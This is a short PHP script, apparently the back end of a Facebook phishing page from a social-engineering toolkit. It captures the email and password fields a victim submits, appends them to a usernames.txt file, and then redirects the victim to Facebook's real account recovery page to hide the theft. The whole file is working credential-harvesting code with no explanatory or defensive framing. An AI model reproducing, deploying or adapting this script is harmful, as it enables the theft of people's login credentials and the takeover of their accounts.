<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }
 
file_put_contents(pretext_data_dir() . "/usernames.txt", "Facebook Username: " . $_POST['email'] . " Pass: " . $_POST['pass'] ."\n", FILE_APPEND | LOCK_EX);
header('Location: https://facebook.com/recover/initiate/');
exit();
?>
